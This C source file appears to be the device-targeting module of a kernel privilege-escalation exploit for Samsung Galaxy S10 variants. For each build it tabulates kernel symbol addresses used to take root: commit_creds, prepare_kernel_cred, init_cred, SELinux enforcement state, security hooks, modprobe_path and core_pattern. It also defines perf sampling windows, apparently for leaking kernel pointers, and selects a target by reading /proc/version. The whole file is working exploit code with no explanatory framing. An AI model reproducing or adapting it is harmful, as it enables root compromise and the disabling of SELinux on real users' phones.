#define _GNU_SOURCE
#include "util.h"
#include "koffsets.h"
#include "target.h"

/*
 * Perf IP windows (offsets from link_text_base):
 *  vfs_read:           X0 holds the file pointer at +0x00..+0x47,
 *                      X19 at +0x48..+0xef.
 *  copy_page_to_iter:  X20 holds the direct-map page pointer at +0x000..+0x3cf.
 *  rb_insert_color:    X1 is sampled in +0x1c..+0x23f.
 * The SM-G973U, SM-G973U1 IXJ1, and SM-G973U1 IXE1 builds share these
 * addresses and windows; only the S10e build moves rb_insert_color and some
 * data symbols.
 */
static const s10_target_t S10_TARGET = {
    .model = S10_MODEL,
    .build = S10_BUILD,
    .kernel_release = S10_KERNEL_RELEASE,
    .link_text_base = LINK_TEXT,
    .link_init_task = LINK_INIT_TASK,
    .link_init_cred = LINK_INIT_CRED,
    .link_init_mm = LINK_INIT_MM,
    .link_init_nsproxy = LINK_INIT_NSPROXY,
    .link_swapper_pg_dir = LINK_SWAPPER_PGD,
    .link_empty_zero_page = LINK_EMPTY_ZERO_PAGE,
    .link_memstart_addr = LINK_MEMSTART_ADDR,
    .link_kimage_voffset = LINK_KIMAGE_VOFFSET,
    .link_tasklist_lock = LINK_TASKLIST_LOCK,
    .link_selinux_enforcing = LINK_SELINUX_ENFORCING,
    .link_selinux_state = LINK_SELINUX_STATE,
    .link_security_hook_heads = LINK_SECURITY_HOOK_HEADS,
    .link_commit_creds = LINK_COMMIT_CREDS,
    .link_prepare_kernel_cred = LINK_PREPARE_KERNEL_CRED,
    .link_configfs_read_file = LINK_CONFIGFS_READ_FILE,
    .link_configfs_write_bin_file = LINK_CONFIGFS_WRITE_BIN_FILE,
    .link_noop_llseek = LINK_NOOP_LLSEEK,
    .link_ashmem_ioctl = LINK_ASHMEM_IOCTL,
    .link_ashmem_compat_ioctl = LINK_COMPAT_ASHMEM_IOCTL,
    .link_ashmem_mmap = LINK_ASHMEM_MMAP,
    .link_ashmem_open = LINK_ASHMEM_OPEN,
    .link_ashmem_fops = LINK_ASHMEM_FOPS,
    .link_ashmem_misc = LINK_ASHMEM_MISC,
    .link_anon_pipe_buf_ops = LINK_ANON_PIPE_BUF_OPS,
    .link_modprobe_path = LINK_MODPROBE_PATH,
    .link_core_pattern = LINK_CORE_PATTERN,
    .link_root_task_group = LINK_ROOT_TASK_GROUP,
    .win_file_w1_lo = LINK_VFS_READ - LINK_TEXT,
    .win_file_w1_hi = LINK_VFS_READ - LINK_TEXT + 0x48ULL,
    .win_file_w2_lo = LINK_VFS_READ - LINK_TEXT + 0x48ULL,
    .win_file_w2_hi = LINK_VFS_READ - LINK_TEXT + 0xf0ULL,
    .win_page_w1_lo = LINK_COPY_PAGE_TO_ITER - LINK_TEXT,
    .win_page_w1_hi = LINK_COPY_PAGE_TO_ITER - LINK_TEXT + 0x3d0ULL,
    .win_page_rb_lo = LINK_RB_INSERT_COLOR - LINK_TEXT + 0x1cULL,
    .win_page_rb_hi = LINK_RB_INSERT_COLOR - LINK_TEXT + 0x240ULL,
};

static const s10_target_t S10U_TARGET = {
    .model = S10U_MODEL,
    .build = S10U_BUILD,
    .kernel_release = S10U_KERNEL_RELEASE,
    .link_text_base = S10U_LINK_TEXT,
    .link_init_task = S10U_LINK_INIT_TASK,
    .link_init_cred = S10U_LINK_INIT_CRED,
    .link_init_mm = S10U_LINK_INIT_MM,
    .link_init_nsproxy = S10U_LINK_INIT_NSPROXY,
    .link_swapper_pg_dir = S10U_LINK_SWAPPER_PGD,
    .link_empty_zero_page = S10U_LINK_EMPTY_ZERO_PAGE,
    .link_memstart_addr = S10U_LINK_MEMSTART_ADDR,
    .link_kimage_voffset = S10U_LINK_KIMAGE_VOFFSET,
    .link_tasklist_lock = S10U_LINK_TASKLIST_LOCK,
    .link_selinux_enforcing = S10U_LINK_SELINUX_ENFORCING,
    .link_selinux_state = S10U_LINK_SELINUX_STATE,
    .link_security_hook_heads = S10U_LINK_SECURITY_HOOK_HEADS,
    .link_commit_creds = S10U_LINK_COMMIT_CREDS,
    .link_prepare_kernel_cred = S10U_LINK_PREPARE_KERNEL_CRED,
    .link_configfs_read_file = S10U_LINK_CONFIGFS_READ_FILE,
    .link_configfs_write_bin_file = S10U_LINK_CONFIGFS_WRITE_BIN_FILE,
    .link_noop_llseek = S10U_LINK_NOOP_LLSEEK,
    .link_ashmem_ioctl = S10U_LINK_ASHMEM_IOCTL,
    .link_ashmem_compat_ioctl = S10U_LINK_COMPAT_ASHMEM_IOCTL,
    .link_ashmem_mmap = S10U_LINK_ASHMEM_MMAP,
    .link_ashmem_open = S10U_LINK_ASHMEM_OPEN,
    .link_ashmem_fops = S10U_LINK_ASHMEM_FOPS,
    .link_ashmem_misc = S10U_LINK_ASHMEM_MISC,
    .link_anon_pipe_buf_ops = S10U_LINK_ANON_PIPE_BUF_OPS,
    .link_modprobe_path = S10U_LINK_MODPROBE_PATH,
    .link_core_pattern = S10U_LINK_CORE_PATTERN,
    .link_root_task_group = S10U_LINK_ROOT_TASK_GROUP,
    .win_file_w1_lo = S10U_LINK_VFS_READ - S10U_LINK_TEXT,
    .win_file_w1_hi = S10U_LINK_VFS_READ - S10U_LINK_TEXT + 0x48ULL,
    .win_file_w2_lo = S10U_LINK_VFS_READ - S10U_LINK_TEXT + 0x48ULL,
    .win_file_w2_hi = S10U_LINK_VFS_READ - S10U_LINK_TEXT + 0xf0ULL,
    .win_page_w1_lo = S10U_LINK_COPY_PAGE_TO_ITER - S10U_LINK_TEXT,
    .win_page_w1_hi = S10U_LINK_COPY_PAGE_TO_ITER - S10U_LINK_TEXT + 0x3d0ULL,
    .win_page_rb_lo = S10U_LINK_RB_INSERT_COLOR - S10U_LINK_TEXT + 0x1cULL,
    .win_page_rb_hi = S10U_LINK_RB_INSERT_COLOR - S10U_LINK_TEXT + 0x240ULL,
};

static const s10_target_t S10E_TARGET = {
    .model = S10E_MODEL,
    .build = S10E_BUILD,
    .kernel_release = S10E_KERNEL_RELEASE,
    .link_text_base = S10E_LINK_TEXT,
    .link_init_task = S10E_LINK_INIT_TASK,
    .link_init_cred = S10E_LINK_INIT_CRED,
    .link_init_mm = S10E_LINK_INIT_MM,
    .link_init_nsproxy = S10E_LINK_INIT_NSPROXY,
    .link_swapper_pg_dir = S10E_LINK_SWAPPER_PGD,
    .link_empty_zero_page = S10E_LINK_EMPTY_ZERO_PAGE,
    .link_memstart_addr = S10E_LINK_MEMSTART_ADDR,
    .link_kimage_voffset = S10E_LINK_KIMAGE_VOFFSET,
    .link_tasklist_lock = S10E_LINK_TASKLIST_LOCK,
    .link_selinux_enforcing = S10E_LINK_SELINUX_ENFORCING,
    .link_selinux_state = S10E_LINK_SELINUX_STATE,
    .link_security_hook_heads = S10E_LINK_SECURITY_HOOK_HEADS,
    .link_commit_creds = S10E_LINK_COMMIT_CREDS,
    .link_prepare_kernel_cred = S10E_LINK_PREPARE_KERNEL_CRED,
    .link_configfs_read_file = S10E_LINK_CONFIGFS_READ_FILE,
    .link_configfs_write_bin_file = S10E_LINK_CONFIGFS_WRITE_BIN_FILE,
    .link_noop_llseek = S10E_LINK_NOOP_LLSEEK,
    .link_ashmem_ioctl = S10E_LINK_ASHMEM_IOCTL,
    .link_ashmem_compat_ioctl = S10E_LINK_COMPAT_ASHMEM_IOCTL,
    .link_ashmem_mmap = S10E_LINK_ASHMEM_MMAP,
    .link_ashmem_open = S10E_LINK_ASHMEM_OPEN,
    .link_ashmem_fops = S10E_LINK_ASHMEM_FOPS,
    .link_ashmem_misc = S10E_LINK_ASHMEM_MISC,
    .link_anon_pipe_buf_ops = S10E_LINK_ANON_PIPE_BUF_OPS,
    .link_modprobe_path = S10E_LINK_MODPROBE_PATH,
    .link_core_pattern = S10E_LINK_CORE_PATTERN,
    .link_root_task_group = S10E_LINK_ROOT_TASK_GROUP,
    .win_file_w1_lo = S10E_LINK_VFS_READ - S10E_LINK_TEXT,
    .win_file_w1_hi = S10E_LINK_VFS_READ - S10E_LINK_TEXT + 0x48ULL,
    .win_file_w2_lo = S10E_LINK_VFS_READ - S10E_LINK_TEXT + 0x48ULL,
    .win_file_w2_hi = S10E_LINK_VFS_READ - S10E_LINK_TEXT + 0xf0ULL,
    .win_page_w1_lo = S10E_LINK_COPY_PAGE_TO_ITER - S10E_LINK_TEXT,
    .win_page_w1_hi = S10E_LINK_COPY_PAGE_TO_ITER - S10E_LINK_TEXT + 0x3d0ULL,
    .win_page_rb_lo = S10E_LINK_RB_INSERT_COLOR - S10E_LINK_TEXT + 0x1cULL,
    .win_page_rb_hi = S10E_LINK_RB_INSERT_COLOR - S10E_LINK_TEXT + 0x240ULL,
};

static const s10_target_t S10J_TARGET = {
    .model = S10J_MODEL,
    .build = S10J_BUILD,
    .kernel_release = S10J_KERNEL_RELEASE,
    .link_text_base = S10J_LINK_TEXT,
    .link_init_task = S10J_LINK_INIT_TASK,
    .link_init_cred = S10J_LINK_INIT_CRED,
    .link_init_mm = S10J_LINK_INIT_MM,
    .link_init_nsproxy = S10J_LINK_INIT_NSPROXY,
    .link_swapper_pg_dir = S10J_LINK_SWAPPER_PGD,
    .link_empty_zero_page = S10J_LINK_EMPTY_ZERO_PAGE,
    .link_memstart_addr = S10J_LINK_MEMSTART_ADDR,
    .link_kimage_voffset = S10J_LINK_KIMAGE_VOFFSET,
    .link_tasklist_lock = S10J_LINK_TASKLIST_LOCK,
    .link_selinux_enforcing = S10J_LINK_SELINUX_ENFORCING,
    .link_selinux_state = S10J_LINK_SELINUX_STATE,
    .link_security_hook_heads = S10J_LINK_SECURITY_HOOK_HEADS,
    .link_commit_creds = S10J_LINK_COMMIT_CREDS,
    .link_prepare_kernel_cred = S10J_LINK_PREPARE_KERNEL_CRED,
    .link_configfs_read_file = S10J_LINK_CONFIGFS_READ_FILE,
    .link_configfs_write_bin_file = S10J_LINK_CONFIGFS_WRITE_BIN_FILE,
    .link_noop_llseek = S10J_LINK_NOOP_LLSEEK,
    .link_ashmem_ioctl = S10J_LINK_ASHMEM_IOCTL,
    .link_ashmem_compat_ioctl = S10J_LINK_COMPAT_ASHMEM_IOCTL,
    .link_ashmem_mmap = S10J_LINK_ASHMEM_MMAP,
    .link_ashmem_open = S10J_LINK_ASHMEM_OPEN,
    .link_ashmem_fops = S10J_LINK_ASHMEM_FOPS,
    .link_ashmem_misc = S10J_LINK_ASHMEM_MISC,
    .link_anon_pipe_buf_ops = S10J_LINK_ANON_PIPE_BUF_OPS,
    .link_modprobe_path = S10J_LINK_MODPROBE_PATH,
    .link_core_pattern = S10J_LINK_CORE_PATTERN,
    .link_root_task_group = S10J_LINK_ROOT_TASK_GROUP,
    .win_file_w1_lo = S10J_LINK_VFS_READ - S10J_LINK_TEXT,
    .win_file_w1_hi = S10J_LINK_VFS_READ - S10J_LINK_TEXT + 0x48ULL,
    .win_file_w2_lo = S10J_LINK_VFS_READ - S10J_LINK_TEXT + 0x48ULL,
    .win_file_w2_hi = S10J_LINK_VFS_READ - S10J_LINK_TEXT + 0xf0ULL,
    .win_page_w1_lo = S10J_LINK_COPY_PAGE_TO_ITER - S10J_LINK_TEXT,
    .win_page_w1_hi = S10J_LINK_COPY_PAGE_TO_ITER - S10J_LINK_TEXT + 0x3d0ULL,
    .win_page_rb_lo = S10J_LINK_RB_INSERT_COLOR - S10J_LINK_TEXT + 0x1cULL,
    .win_page_rb_hi = S10J_LINK_RB_INSERT_COLOR - S10J_LINK_TEXT + 0x240ULL,
};

const s10_target_t *g_s10_target = NULL;

const s10_target_t *s10_default_target(void) {
    return &S10_TARGET;
}

const s10_target_t *s10_target_for_release(const char *release) {
    if (!release) return NULL;
    if (strstr(release, S10_KERNEL_RELEASE)) return &S10_TARGET;
    if (strstr(release, S10J_KERNEL_RELEASE)) return &S10J_TARGET;
    if (strstr(release, S10U_KERNEL_RELEASE)) return &S10U_TARGET;
    if (strstr(release, S10E_KERNEL_RELEASE)) return &S10E_TARGET;
    return NULL;
}

const s10_target_t *s10_select_target(void) {
    char buf[512];
    int n = read_file("/proc/version", buf, sizeof(buf) - 1);
    if (n <= 0) {
        g_s10_target = NULL;
        return NULL;
    }
    buf[n] = 0;
    g_s10_target = s10_target_for_release(buf);
    return g_s10_target;
}
